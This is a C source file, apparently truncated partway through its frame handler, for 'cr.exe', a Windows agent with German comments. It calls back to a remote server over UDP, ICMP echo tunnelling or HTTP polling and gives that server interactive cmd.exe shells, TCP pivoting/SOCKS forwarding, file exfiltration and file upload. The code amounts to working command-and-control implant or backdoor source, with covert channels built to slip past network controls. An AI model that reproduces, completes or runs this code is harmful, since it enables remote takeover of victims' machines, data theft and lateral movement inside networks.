/*
 * cr.exe — Courier-v2-Agent fuer Windows (Gegenstueck zu crl unter Linux)
 *
 *   cr.exe <IP> [Port]     UDP (Default 443)
 *   cr.exe -i <IP>         ICMP via IcmpSendEcho (kein Admin, kein Port)
 *
 * Streams 1..64: Kind 0 = ConPTY/Pipes, Kind 1 = TCP. Der Server treibt damit
 * Shell, Pivot (SOCKS/Forward) und Scan.
 */
#define _WIN32_WINNT 0x0A00
#define WIN32_LEAN_AND_MEAN
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <iphlpapi.h>
#include <icmpapi.h>
#include <tlhelp32.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#define MAGIC0 'C'
#define MAGIC1 'R'
#define VERSION 2
enum { T_HELLO = 1, T_ACKHELLO, T_DATA, T_OUT, T_ACK, T_PING, T_PONG, T_BYE,
       T_OPEN, T_OPENOK, T_OPENERR, T_STREAM, T_CLOSE };
#define K_PTY 0
#define K_TCP 1
#define F_START 1
#define F_LAST  2
#define HDR_LEN 15
#define MAX_BODY 1200
#define FRAME_MAX (HDR_LEN + MAX_BODY)
#define RETRY_MS 300
#define MAX_TRIES 6
/* Webtransport ist traege (HTTP-RTT im Sekundenbereich): langsamer nachfassen. */
#define RETRY_MS_WEB 2000
#define MAX_TRIES_WEB 10
#define RETRY_NOW() (g_web_mode ? RETRY_MS_WEB : RETRY_MS)
#define TRIES_NOW() (g_web_mode ? MAX_TRIES_WEB : MAX_TRIES)
#define PING_MS 1500
#define DEAD_MS 12000
#define HELLO_MS 2000
#define HELLO_TRIES 60
#define HELLO_TRIES_WEB 300
#define HELLO_LIMIT() (g_web_mode ? HELLO_TRIES_WEB : HELLO_TRIES)
#define OB_SIZE 8
#define OB_MAX 64
#define OB_LIMIT() (g_web_mode ? OB_MAX : OB_SIZE)
#define MAX_SID 64
#define RING 65536

typedef struct stream {
    int id, kind;
    SOCKET sock;                 /* kind 1 */
    HANDLE in, out;              /* kind 0 (Pipe-Enden) */
    HANDLE thr;
    volatile LONG run, eof;
    int conpty;
    unsigned char *ring;
    int head, tail, len;
    CRITICAL_SECTION lk;
} stream_t;

static SOCKET g_udp = INVALID_SOCKET;
static HANDLE g_icmp = NULL;
static int g_icmp_mode;
static int g_web_mode;
static int g_dbg;
static char g_web_host[256];
static unsigned short g_web_port = 80;
static char g_web_path[512];
static char g_web_key[80];
static char g_web_sid[16];
static unsigned char g_wbuf[32768];
static int g_wlen;
static struct sockaddr_in g_peer;
static unsigned char g_cid[4], g_token[4];
static unsigned short g_seq, g_expect;

/* Reorder-Puffer: ueber langsame Transporte kommen Frames auch mal vorauseilend. */
#define RXQ_SLOTS 16
static unsigned char g_rxq[RXQ_SLOTS][FRAME_MAX];
static unsigned short g_rxq_len[RXQ_SLOTS];
static unsigned short g_rxq_seq[RXQ_SLOTS];
static int g_connected, g_die;
static DWORD g_last_pong, g_next_hello, g_next_ping, g_sleep_until;
static stream_t *g_streams[MAX_SID + 1];

typedef struct {
    unsigned char data[FRAME_MAX];
    int len;
    unsigned short seq;
    int tries;
    DWORD due;
    int sent;
} slot_t;

static slot_t g_ob[OB_MAX];
static int g_ob_count;
static int g_busy;
static char g_pend[8][4096];
static int g_pend_n;
static unsigned char g_rx[FRAME_MAX];
static int g_rx_len;

static void do_open(unsigned char sid, unsigned char kind, const char *target);
static void stream_close(unsigned char sid);
static void stream_destroy(stream_t *st);
static void dispatch(char *line);
static void handle(unsigned char *f, int n);

/* Frame fuer spaetere Verarbeitung puffern (heil t Reihenfolge). */
static void rxq_put(const unsigned char *f, int n)
{
    int i, slot = -1;
    unsigned short seq = (unsigned short)((f[5] << 8) | f[6]);

    if (n > FRAME_MAX)
        return;
    for (i = 0; i < RXQ_SLOTS; i++) {
        if (g_rxq_len[i] && g_rxq_seq[i] == seq)
            return;                       /* schon gepuffert */
        if (!g_rxq_len[i] && slot < 0)
            slot = i;
    }
    if (slot < 0)
        return;
    memcpy(g_rxq[slot], f, (size_t)n);
    g_rxq_len[slot] = (unsigned short)n;
    g_rxq_seq[slot] = seq;
}

/* Gepufferte Frames nachziehen, solange sie in die Sequenz passen. */
static void rxq_drain(void)
{
    int i, again = 1;

    while (again) {
        again = 0;
        for (i = 0; i < RXQ_SLOTS; i++) {
            unsigned char tmp[FRAME_MAX];
            int n;

            if (!g_rxq_len[i] || g_rxq_seq[i] != g_expect)
                continue;
            n = g_rxq_len[i];
            memcpy(tmp, g_rxq[i], (size_t)n);
            g_rxq_len[i] = 0;
            handle(tmp, n);
            again = 1;
            break;
        }
    }
}

static DWORD now_ms(void) { return GetTickCount(); }

static unsigned int fnv32(unsigned int h, const void *p, int n)
{
    const unsigned char *b = p;
    while (n-- > 0) h = (h ^ *b++) * 0x01000193u;
    return h;
}

static unsigned long long fnv64_update(unsigned long long h, const void *p, int n)
{
    const unsigned char *b = p;
    while (n-- > 0) h = (h ^ *b++) * 0x100000001B3ull;
    return h;
}

static unsigned long long fnv64(const void *p, int n)
{
    return fnv64_update(0xCBF29CE484222325ull, p, n);
}

static void hexify(char *dst, unsigned long long v)
{
    sprintf(dst, "%016llx", v);
}

/* ---------- Ausgangspuffer ---------- */
static int q_push(const unsigned char *frame, int len, unsigned short seq)
{
    slot_t *s;
    if (g_ob_count >= OB_LIMIT())
        return 0;
    s = &g_ob[g_ob_count];
    memcpy(s->data, frame, len);
    s->len = len;
    s->seq = seq;
    s->tries = 0;
    s->due = now_ms();
    s->sent = 0;
    g_ob_count++;
    return 1;
}

static void q_shift(void)
{
    if (!g_ob_count)
        return;
    memmove(&g_ob[0], &g_ob[1], sizeof(slot_t) * (g_ob_count - 1));
    g_ob_count--;
}

static void q_ack(unsigned short ack)
{
    while (g_ob_count && (short)(g_ob[0].seq - ack) < 0)
        q_shift();
}

static int frame_make(unsigned char *out, unsigned char type, unsigned char sid,
                      unsigned char flags, unsigned short seq, unsigned short ack,
                      const void *body, int len)
{
    unsigned char tb[6];
    unsigned int tag;

    out[0] = MAGIC0;
    out[1] = MAGIC1;
    out[2] = type;
    out[3] = sid;
    out[4] = flags;
    out[5] = (unsigned char)(seq >> 8);
    out[6] = (unsigned char)seq;
    out[7] = (unsigned char)(ack >> 8);
    out[8] = (unsigned char)ack;
    out[13] = (unsigned char)(len >> 8);
    out[14] = (unsigned char)len;
    memcpy(tb, g_token, 4);
    tb[4] = out[5];
    tb[5] = out[6];
    tag = fnv32(0x811C9DC5u, tb, 6);
    out[9] = (unsigned char)(tag >> 24);
    out[10] = (unsigned char)(tag >> 16);
    out[11] = (unsigned char)(tag >> 8);
    out[12] = (unsigned char)tag;
    if (len)
        memcpy(out + HDR_LEN, body, len);
    return HDR_LEN + len;
}

static int q_frame(unsigned char type, unsigned char sid, unsigned char flags,
                   const void *body, int len)
{
    unsigned char buf[FRAME_MAX];
    unsigned short seq = 0;

    if (len < 0 || len > MAX_BODY)
        return 0;
    if (type != T_HELLO) {
        seq = g_seq;
        g_seq = (unsigned short)(g_seq + 1);
        if (!g_seq)
            g_seq = 1;
    }
    return q_push(buf, frame_make(buf, type, sid, flags, seq, g_expect, body, len), seq);
}

/* ---------- Transport ---------- */
static int t_send(const unsigned char *buf, int len)
{
    if (g_web_mode) {
        if (g_wlen + len <= (int)sizeof(g_wbuf)) {
            memcpy(g_wbuf + g_wlen, buf, (size_t)len);
            g_wlen += len;
        }
        return 1;
    }
    if (g_icmp_mode) {
        unsigned char reply[sizeof(ICMP_ECHO_REPLY) + FRAME_MAX + 16];
        PICMP_ECHO_REPLY pr = (PICMP_ECHO_REPLY)reply;
        DWORD n = IcmpSendEcho(g_icmp, g_peer.sin_addr.s_addr, (LPVOID)buf, (WORD)len,
                               NULL, reply, sizeof(reply), RETRY_MS);
        if (n == 0 || pr->Status != IP_SUCCESS || !pr->Data || pr->DataSize < HDR_LEN)
            return 0;
        if (pr->DataSize > sizeof(g_rx))
            return 0;
        memcpy(g_rx, pr->Data, pr->DataSize);
        g_rx_len = (int)pr->DataSize;
        return 1;
    }
    return send(g_udp, (const char *)buf, len, 0) == len;
}

static void q_transmit(void)
{
    int i;

    for (i = 0; i < OB_LIMIT() && g_ob_count; i++) {
        slot_t *s = &g_ob[0];
        if (s->sent && s->due > now_ms())
            break;
        if (s->sent && s->tries >= TRIES_NOW()) {
            q_shift();
            continue;
        }
        s->tries++;
        s->due = now_ms() + RETRY_NOW();
        s->sent = 1;
        t_send(s->data, s->len);
        if (g_icmp_mode)
            break;                       /* ICMP: ein Echo pro Durchlauf */
    }
}

static void send_ack(void)
{
    unsigned char f[FRAME_MAX];
    int n = frame_make(f, T_ACK, 0, 0, 0, g_expect, NULL, 0);
    t_send(f, n);
}

/* ---------- Ausgabe ---------- */
static void pump_rx_once(void);

/* ---------- HTTP-Proxy (Web-Modus) ---------- */
static int url_parse(const char *url)
{
    const char *p = url, *slash;
    char *colon;

    if (strncmp(p, "http://", 7) != 0)
        return 0;
    p += 7;
    slash = strchr(p, '/');
    if (!slash || (size_t)(slash - p) >= sizeof(g_web_host))
        return 0;
    memcpy(g_web_host, p, (size_t)(slash - p));
    g_web_host[slash - p] = 0;
    colon = strchr(g_web_host, ':');
    if (colon) {
        *colon++ = 0;
        g_web_port = (unsigned short)atoi(colon);
    }
    snprintf(g_web_path, sizeof(g_web_path), "%s", slash);
    return 1;
}

/* Chunked-Transfer dekodieren (in-place). Gibt die neue Laenge zurueck. */
static int dechunk(unsigned char *b, int n)
{
    int in = 0, out = 0;

    while (in < n) {
        int v = 0, digits = 0;

        while (in < n) {
            int c = b[in], d;
            if (c >= '0' && c <= '9') d = c - '0';
            else if (c >= 'a' && c <= 'f') d = c - 'a' + 10;
            else if (c >= 'A' && c <= 'F') d = c - 'A' + 10;
            else break;
            v = v * 16 + d;
            in++;
            digits++;
        }
        while (in < n && b[in] != '\n') in++;   /* Chunk-Extensions/Rest */
        if (in < n) in++;
        if (!digits || v <= 0) break;           /* Endchunk oder Unsinn */
        if (in + v > n) v = n - in;
        memmove(b + out, b + in, (size_t)v);
        out += v;
        in += v;
        if (in < n && b[in] == '\r') in++;
        if (in < n && b[in] == '\n') in++;
    }
    return out;
}

/* Sagt der Header "Transfer-Encoding: chunked"? (case-insensitiv) */
static int hdr_chunked(const char *h)
{
    static const char pat[] = "transfer-encoding:";
    int i, j;

    for (i = 0; h[i]; i++) {
        for (j = 0; pat[j]; j++) {
            int c = (unsigned char)h[i + j];
            if (c >= 'A' && c <= 'Z') c += 32;
            if (c != pat[j]) break;
        }
        if (!pat[j]) {
            const char *p = h + i + j;
            while (*p == ' ' || *p == '\t') p++;
            if ((p[0] == 'c' || p[0] == 'C') && (p[1] == 'h' || p[1] == 'H'))
                return 1;
        }
    }
    return 0;
}

static int http_call(const char *method, const char *query,
                     const unsigned char *body, int blen,
                     unsigned char *resp, int cap)
{
    struct sockaddr_in sa;
    char req[1024];
    u_long nb = 1;
    int n, total = 0, to = 8000, hl = 0, chunked = 0;
    unsigned char buf[2048];
    SOCKET s;

    s = socket(AF_INET, SOCK_STREAM, 0);
    if (s == INVALID_SOCKET)
        return -1;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_port = htons(g_web_port);
    sa.sin_addr.s_addr = inet_addr(g_web_host);
    if (sa.sin_addr.s_addr == INADDR_NONE) {
        struct addrinfo hints, *res = NULL;
        memset(&hints, 0, sizeof(hints));
        hints.ai_family = AF_INET;
        hints.ai_socktype = SOCK_STREAM;
        if (getaddrinfo(g_web_host, NULL, &hints, &res) != 0 || !res) {
            closesocket(s);
            return -1;
        }
        sa.sin_addr = ((struct sockaddr_in *)res->ai_addr)->sin_addr;
        freeaddrinfo(res);
    }
    ioctlsocket(s, FIONBIO, &nb);
    if (connect(s, (struct sockaddr *)&sa, sizeof(sa)) == SOCKET_ERROR) {
        fd_set wf;
        struct timeval tv = { 8, 0 };
        if (WSAGetLastError() != WSAEWOULDBLOCK) {
            closesocket(s);
            return -1;
        }
        FD_ZERO(&wf);
        FD_SET(s, &wf);
        if (select(0, NULL, &wf, NULL, &tv) <= 0) {
            closesocket(s);
            return -1;
        }
    }
    nb = 0;
    ioctlsocket(s, FIONBIO, &nb);
    setsockopt(s, SOL_SOCKET, SO_RCVTIMEO, (const char *)&to, sizeof(to));
    setsockopt(s, SOL_SOCKET, SO_SNDTIMEO, (const char *)&to, sizeof(to));

    n = snprintf(req, sizeof(req),
                 "%s %s%s HTTP/1.0\r\nHost: %s\r\nUser-Agent: cr\r\n"
                 "Connection: close\r\nContent-Length: %d\r\n\r\n",
                 method, g_web_path, query, g_web_host, blen);
    if (send(s, req, n, 0) != n) {
        closesocket(s);
        return -1;
    }
    if (blen > 0 && send(s, (const char *)body, blen, 0) != blen) {
        closesocket(s);
        return -1;
    }
    /* Header bis \r\n\r\n ueberspringen, dabei fuer chunked-Erkennung mitschreiben */
    {
        static const char end[] = "\r\n\r\n";
        char hdr[2048];
        int hit = 0, hi = 0;

        while (hit < 4) {
            n = recv(s, (char *)buf, 1, 0);
            if (n <= 0) {
                closesocket(s);
                return -1;
            }
            if (hi < (int)sizeof(hdr) - 1)
                hdr[hi++] = (char)buf[0];
            hit = (buf[0] == end[hit]) ? hit + 1 : (buf[0] == end[0] ? 1 : 0);
            if (++hl > 4096) {
                closesocket(s);
                return -1;
            }
        }
        hdr[hi] = '\0';
        chunked = hdr_chunked(hdr);
    }
    while (total < cap) {
        n = recv(s, (char *)buf, (int)sizeof(buf), 0);
        if (n <= 0)
            break;
        if (total + n > cap)
            n = cap - total;
        memcpy(resp + total, buf, (size_t)n);
        total += n;
    }
    closesocket(s);
    if (chunked)
        total = dechunk(resp, total);
    return total;
}

static void web_flush(void)
{
    char query[256];
    unsigned char scratch[512];
    int n;

    if (!g_wlen)
        return;
    snprintf(query, sizeof(query), "?a=push&k=%s&sid=%s&dir=up", g_web_key, g_web_sid);
    n = http_call("POST", query, g_wbuf, g_wlen, scratch, sizeof(scratch));
    if (n >= 0)
        g_wlen = 0;
}

static int web_poll(void)
{
    unsigned char resp[16384];
    char query[256];
    int n, off = 0;

    snprintf(query, sizeof(query), "?a=pull&k=%s&sid=%s&dir=down&t=1", g_web_key, g_web_sid);
    n = http_call("GET", query, NULL, 0, resp, sizeof(resp));
    while (off + HDR_LEN <= n) {
        int fl = (resp[off + 13] << 8) | resp[off + 14];
        if (off + HDR_LEN + fl > n)
            break;
        handle(resp + off, HDR_LEN + fl);
        off += HDR_LEN + fl;
    }
    return n;
}

static void wait_slot(void)
{
    int guard = 0;
    while (g_ob_count >= OB_LIMIT() && guard++ < 1500) {
        fd_set rf;
        struct timeval tv = { 0, 2000 };
        if (g_web_mode) {
            int pr;
            web_poll();
            web_flush();
            pr = web_poll();
            if (pr < 0)
                Sleep(250);                /* Webspace weg (503): nicht heizen */
            continue;
        }
        FD_ZERO(&rf);
        FD_SET(g_udp, &rf);
        if (select(0, &rf, NULL, NULL, &tv) > 0)
            pump_rx_once();
        q_transmit();
    }
    if (g_ob_count >= OB_LIMIT())
        q_shift();
}

static void out_write(const unsigned char *buf, int len, int sid, int first)
{
    int off = 0;
    while (len > 0) {
        int chunk = len > 1000 ? 1000 : len;
        wait_slot();
        q_frame(T_OUT, (unsigned char)sid,
                (unsigned char)((first && !off) ? F_START : 0), buf + off, chunk);
        off += chunk;
        len -= chunk;
        buf += chunk;
    }
}

static void out_str(const char *s, int sid)
{
    out_write((const unsigned char *)s, (int)strlen(s), sid, 1);
}


/* ---------- Ringe ---------- */
static void ring_put(stream_t *s, const unsigned char *src, int n)
{
    int done = 0;
    EnterCriticalSection(&s->lk);
    while (done < n && s->len < RING) {
        s->ring[s->head] = src[done++];
        s->head = (s->head + 1) % RING;
        s->len++;
    }
    LeaveCriticalSection(&s->lk);
}

static int ring_get(stream_t *s, unsigned char *dst, int cap)
{
    int done = 0;
    EnterCriticalSection(&s->lk);
    while (done < cap && s->len > 0) {
        dst[done++] = s->ring[s->tail];
        s->tail = (s->tail + 1) % RING;
        s->len--;
    }
    LeaveCriticalSection(&s->lk);
    return done;
}

static int ring_len(stream_t *s)
{
    int n;
    EnterCriticalSection(&s->lk);
    n = s->len;
    LeaveCriticalSection(&s->lk);
    return n;
}

static DWORD WINAPI stream_reader(LPVOID arg)
{
    stream_t *s = arg;
    unsigned char buf[2048];
    DWORD r;
    int n;

    while (s->run) {
        if (s->kind == K_TCP) {
            n = recv(s->sock, (char *)buf, sizeof(buf), 0);
            if (n == SOCKET_ERROR) {
                if (WSAGetLastError() == WSAEWOULDBLOCK) {
                    Sleep(3);
                    continue;
                }
                break;
            }
        } else {
            if (!ReadFile(s->out, buf, sizeof(buf), &r, NULL))
                break;
            n = (int)r;
        }
        if (n <= 0)
            break;
        ring_put(s, buf, n);
    }
    s->eof = 1;
    return 0;
}

static void stream_stop(stream_t *s)
{
    if (!s || !s->run)
        return;
    s->run = 0;
    if (s->thr) {
        WaitForSingleObject(s->thr, 1200);
        CloseHandle(s->thr);
        s->thr = NULL;
    }
    if (s->kind == K_TCP) {
        if (s->sock != INVALID_SOCKET)
            closesocket(s->sock);
        s->sock = INVALID_SOCKET;
    } else {
        if (s->in != INVALID_HANDLE_VALUE)
            CloseHandle(s->in);
        if (s->out != INVALID_HANDLE_VALUE)
            CloseHandle(s->out);
        s->in = s->out = INVALID_HANDLE_VALUE;
    }
}

static stream_t *stream_new(int id, int kind)
{
    stream_t *s = (stream_t *)calloc(1, sizeof(*s));
    if (!s)
        return NULL;
    s->ring = (unsigned char *)malloc(RING);
    if (!s->ring) {
        free(s);
        return NULL;
    }
    s->id = id;
    s->kind = kind;
    s->sock = INVALID_SOCKET;
    s->in = s->out = INVALID_HANDLE_VALUE;
    s->run = 1;
    InitializeCriticalSection(&s->lk);
    return s;
}

static int stream_start(stream_t *s)
{
    s->thr = CreateThread(NULL, 0, stream_reader, s, 0, NULL);
    return s->thr != NULL;
}


/* ---------- Dateitransfer (eingehend) ---------- */
static HANDLE g_put_fd = INVALID_HANDLE_VALUE;
static char g_put_name[MAX_PATH], g_put_tmp[MAX_PATH + 16];
static unsigned long long g_put_size, g_put_got, g_put_hash, g_put_calc;

/* ---------- Verbs ---------- */
static void cmd_pwd(void)
{
    char buf[MAX_PATH];
    if (GetCurrentDirectoryA(MAX_PATH, buf))
        out_str(buf, 0);
    out_str("\r\n", 0);
}

static void cmd_cd(const char *path)
{
    if (!*path)
        path = getenv("USERPROFILE");
    if (path && SetCurrentDirectoryA(path))
        cmd_pwd();
    else
        out_str("cd: Pfad nicht gefunden\r\n", 0);
}

static void cmd_ls(const char *path)
{
    char pat[MAX_PATH * 2], line[MAX_PATH + 64];
    WIN32_FIND_DATAA fd;
    HANDLE h;

    if (!*path)
        path = ".";
    snprintf(pat, sizeof(pat), "%s\\*", path);
    h = FindFirstFileA(pat, &fd);
    if (h == INVALID_HANDLE_VALUE) {
        out_str("ls: nicht lesbar oder leer\r\n", 0);
        return;
    }
    do {
        if (!strcmp(fd.cFileName, ".") || !strcmp(fd.cFileName, ".."))
            continue;
        snprintf(line, sizeof(line), "%s %12llu  %s\r\n",
                 (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) ? "d" : "-",
                 ((unsigned long long)fd.nFileSizeHigh << 32) | fd.nFileSizeLow,
                 fd.cFileName);
        out_str(line, 0);
    } while (FindNextFileA(h, &fd));
    FindClose(h);
    out_str("\r\n", 0);
}

static void out_blob(const unsigned char *b, int len)
{
    int off = 0;
    while (len > 0) {
        int chunk = len > 1000 ? 1000 : len;
        unsigned char flags = (unsigned char)((off == 0 ? F_START : 0) |
                                              (chunk >= len ? F_LAST : 0));
        wait_slot();
        q_frame(T_OUT, 0, flags, b + off, chunk);
        off += chunk;
        len -= chunk;
    }
}

static void cmd_cat(const char *path)
{
    HANDLE h;
    LARGE_INTEGER sz;
    unsigned char *data;
    DWORD got = 0, part;
    const char *base = path, *p;
    char meta[600];

    if (*path == '"' && strlen(path) > 2) {
        static char clean[MAX_PATH];
        snprintf(clean, sizeof(clean), "%.*s", (int)strlen(path) - 2, path + 1);
        path = clean;
    }
    for (p = path; *p; p++)
        if (*p == '\\' || *p == '/')
            base = p + 1;
    h = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                    NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) {
        out_str("cat: Datei nicht lesbar\r\n", 0);
        return;
    }
    if (!GetFileSizeEx(h, &sz) || sz.QuadPart > (64LL << 20)) {
        CloseHandle(h);
        out_str("cat: zu gross (>64 MB)\r\n", 0);
        return;
    }
    data = (unsigned char *)malloc((size_t)sz.QuadPart + 1);
    if (!data) {
        CloseHandle(h);
        out_str("cat: kein Speicher\r\n", 0);
        return;
    }
    while (got < (DWORD)sz.QuadPart &&
           ReadFile(h, data + got, (DWORD)sz.QuadPart - got, &part, NULL) && part)
        got += part;
    CloseHandle(h);
    snprintf(meta, sizeof(meta), "XFER-OUT %s %lu %016llx", base, (unsigned long)got,
             fnv64(data, (int)got));
    out_str(meta, 0);
    out_blob(data, (int)got);
    if (!got) {
        wait_slot();
        q_frame(T_OUT, 0, F_START | F_LAST, "", 0);
    }
    free(data);
}

static void cmd_put(const char *args)
{
    char name[MAX_PATH], hash[32], msg[600];

    if (sscanf(args, "%259s %llu %31s", name, &g_put_size, hash) != 3) {
        out_str("put: Syntax\r\n", 0);
        return;
    }
    if (g_put_fd != INVALID_HANDLE_VALUE)
        CloseHandle(g_put_fd);
    snprintf(g_put_name, sizeof(g_put_name), "%s", name);
    snprintf(g_put_tmp, sizeof(g_put_tmp), "%s.crpart", name);
    g_put_fd = CreateFileA(g_put_tmp, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS,
                           FILE_ATTRIBUTE_NORMAL, NULL);
    if (g_put_fd == INVALID_HANDLE_VALUE) {
        out_str("put: nicht schreibbar\r\n", 0);
        return;
    }
    g_put_hash = _strtoui64(hash, NULL, 16);
    g_put_got = 0;
    g_put_calc = 0xCBF29CE484222325ull;
    snprintf(msg, sizeof(msg), "XFER-IN %s %llu %s\r\n", name, g_put_size, hash);
    out_str(msg, 0);
}

static void put_data(const unsigned char *b, int n, int last)
{
    DWORD w = 0;
    char calc[32], msg[600];

    WriteFile(g_put_fd, b, (DWORD)n, &w, NULL);
    g_put_got += w;
    g_put_calc = fnv64_update(g_put_calc, b, (int)w);
    if (!last)
        return;
    CloseHandle(g_put_fd);
    g_put_fd = INVALID_HANDLE_VALUE;
    hexify(calc, g_put_calc);
    snprintf(msg, sizeof(msg), "%016llx", g_put_hash);
    if (g_put_got == g_put_size && !strcmp(calc, msg)) {
        MoveFileExA(g_put_tmp, g_put_name, MOVEFILE_REPLACE_EXISTING);
        snprintf(msg, sizeof(msg), "put OK: %s (%llu B)\r\n", g_put_name, g_put_got);
    } else {
        DeleteFileA(g_put_tmp);
        snprintf(msg, sizeof(msg), "put FEHLER: %s\r\n", g_put_name);
    }
    out_str(msg, 0);
}

typedef HRESULT (WINAPI *PFN_CreatePseudoConsole)(COORD, HANDLE, HANDLE, DWORD, HPCON *);
typedef void    (WINAPI *PFN_ClosePseudoConsole)(HPCON);

static PFN_CreatePseudoConsole pCreatePC;
static PFN_ClosePseudoConsole  pClosePC;

static int spawn_shell(stream_t *st)
{
    HANDLE in_r = INVALID_HANDLE_VALUE, in_w = INVALID_HANDLE_VALUE;
    HANDLE out_r = INVALID_HANDLE_VALUE, out_w = INVALID_HANDLE_VALUE;
    STARTUPINFOEXA si;
    PROCESS_INFORMATION pi;
    SIZE_T attr_size = 0;
    COORD size = { 140, 40 };
    char cmd[] = "cmd.exe /K cd /d %USERPROFILE%";
    HPCON pc = NULL;

    if (getenv("CR_PIPES"))
        pCreatePC = NULL;
    if (pCreatePC) {
        if (!CreatePipe(&in_r, &in_w, NULL, 0))
            return 0;
        if (!CreatePipe(&out_r, &out_w, NULL, 0)) {
            CloseHandle(in_r);
            CloseHandle(in_w);
            return 0;
        }
        if (SUCCEEDED(pCreatePC(size, in_r, out_w, 0, &pc))) {
            memset(&si, 0, sizeof(si));
            memset(&pi, 0, sizeof(pi));
            InitializeProcThreadAttributeList(NULL, 1, 0, &attr_size);
            si.lpAttributeList = (LPPROC_THREAD_ATTRIBUTE_LIST)malloc(attr_size);
            if (si.lpAttributeList &&
                InitializeProcThreadAttributeList(si.lpAttributeList, 1, 0, &attr_size) &&
                UpdateProcThreadAttribute(si.lpAttributeList, 0,
                                          PROC_THREAD_ATTRIBUTE_PSEUDOCONSOLE,
                                          pc, sizeof(HPCON), NULL, NULL)) {
                si.StartupInfo.cb = sizeof(si);
                if (CreateProcessA(NULL, cmd, NULL, NULL, FALSE,
                                   EXTENDED_STARTUPINFO_PRESENT, NULL, NULL,
                                   &si.StartupInfo, &pi)) {
                    CloseHandle(in_r);
                    CloseHandle(out_w);
                    st->in = in_w;
                    st->out = out_r;
                    CloseHandle(pi.hThread);
                    CloseHandle(pi.hProcess);
                    st->conpty = 1;
                    return 1;
                }
            }
            if (pc && pClosePC)
                pClosePC(pc);
        }
        CloseHandle(in_r);
        CloseHandle(in_w);
        CloseHandle(out_r);
        CloseHandle(out_w);
    }

    {
        SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };
        if (!CreatePipe(&in_r, &in_w, &sa, 0))
            return 0;
        if (!CreatePipe(&out_r, &out_w, &sa, 0)) {
            CloseHandle(in_r);
            CloseHandle(in_w);
            return 0;
        }
        SetHandleInformation(in_w, HANDLE_FLAG_INHERIT, 0);
        SetHandleInformation(out_r, HANDLE_FLAG_INHERIT, 0);
        memset(&si, 0, sizeof(si));
        si.StartupInfo.cb = sizeof(si);
        si.StartupInfo.dwFlags = STARTF_USESTDHANDLES;
        si.StartupInfo.hStdInput = in_r;
        si.StartupInfo.hStdOutput = out_w;
        si.StartupInfo.hStdError = out_w;
        if (!CreateProcessA(NULL, cmd, NULL, NULL, TRUE, CREATE_NO_WINDOW,
                            NULL, NULL, &si.StartupInfo, &pi)) {
            CloseHandle(in_r);
            CloseHandle(in_w);
            CloseHandle(out_r);
            CloseHandle(out_w);
            return 0;
        }
        CloseHandle(in_r);
        CloseHandle(out_w);
        st->in = in_w;
        st->out = out_r;
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
        return 1;
    }
}

static SOCKET tcp_connect(const char *target)
{
    char host[256], *colon;
    struct addrinfo hints, *res = NULL, *cur;
    SOCKET s = INVALID_SOCKET;

    snprintf(host, sizeof(host), "%s", target);
    colon = strrchr(host, ':');
    if (!colon)
        return INVALID_SOCKET;
    *colon++ = 0;

    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    if (getaddrinfo(host, colon, &hints, &res) != 0)
        return INVALID_SOCKET;
    for (cur = res; cur; cur = cur->ai_next) {
        u_long nb = 1;
        fd_set wf, ef;
        struct timeval tv = { 4, 0 };
        int err = 0, el = sizeof(err);

        s = socket(cur->ai_family, cur->ai_socktype, cur->ai_protocol);
        if (s == INVALID_SOCKET)
            continue;
        ioctlsocket(s, FIONBIO, &nb);
        if (connect(s, cur->ai_addr, (int)cur->ai_addrlen) == 0)
            break;
        if (WSAGetLastError() != WSAEWOULDBLOCK) {
            closesocket(s);
            s = INVALID_SOCKET;
            continue;
        }
        FD_ZERO(&wf);
        FD_ZERO(&ef);
        FD_SET(s, &wf);
        FD_SET(s, &ef);
        if (select(0, NULL, &wf, &ef, &tv) > 0 &&
            getsockopt(s, SOL_SOCKET, SO_ERROR, (char *)&err, &el) == 0 && !err)
            break;
        closesocket(s);
        s = INVALID_SOCKET;
    }
    freeaddrinfo(res);
    return s;
}

static void stream_destroy(stream_t *st)
{
    stream_stop(st);
    DeleteCriticalSection(&st->lk);
    free(st->ring);
    free(st);
}

static void do_open(unsigned char sid, unsigned char kind, const char *target)
{
    stream_t *st;

    if (sid < 1 || sid > MAX_SID || g_streams[sid]) {
        q_frame(T_OPENERR, sid, 0, "sid belegt", 10);
        return;
    }
    st = stream_new(sid, kind == K_TCP ? K_TCP : K_PTY);
    if (!st) {
        q_frame(T_OPENERR, sid, 0, "thread fehlgeschlagen", 20);
        return;
    }
    if (st->kind == K_TCP) {
        st->sock = tcp_connect(target);
        if (st->sock == INVALID_SOCKET) {
            stream_destroy(st);
            q_frame(T_OPENERR, sid, 0, "connect fehlgeschlagen", 21);
            return;
        }
    } else if (!spawn_shell(st)) {
        stream_destroy(st);
        q_frame(T_OPENERR, sid, 0, "pty fehlgeschlagen", 17);
        return;
    }
    if (!stream_start(st)) {
        stream_destroy(st);
        q_frame(T_OPENERR, sid, 0, "thread fehlgeschlagen", 20);
        return;
    }
    g_streams[sid] = st;
    q_frame(T_OPENOK, sid, 0, NULL, 0);
}

static void stream_close(unsigned char sid)
{
    stream_t *st = (sid <= MAX_SID) ? g_streams[sid] : NULL;
    if (!st)
        return;
    g_streams[sid] = NULL;
    stream_destroy(st);
}


/* ---------- Frames ---------- */
static void handle(unsigned char *f, int n)
{
    unsigned char type, sid, flags, tb[6];
    unsigned short seq, ack, len;
    unsigned int tag;

    if (n < HDR_LEN || f[0] != MAGIC0 || f[1] != MAGIC1)
        return;
    type = f[2];
    sid = f[3];
    flags = f[4];
    seq = (unsigned short)((f[5] << 8) | f[6]);
    ack = (unsigned short)((f[7] << 8) | f[8]);
    len = (unsigned short)((f[13] << 8) | f[14]);
    if (n < HDR_LEN + (int)len)
        return;

    if (type != T_HELLO && type != T_ACKHELLO) {
        memcpy(tb, g_token, 4);
        tb[4] = f[5];
        tb[5] = f[6];
        tag = fnv32(0x811C9DC5u, tb, 6);
        if (tag != (((unsigned)f[9] << 24) | ((unsigned)f[10] << 16) |
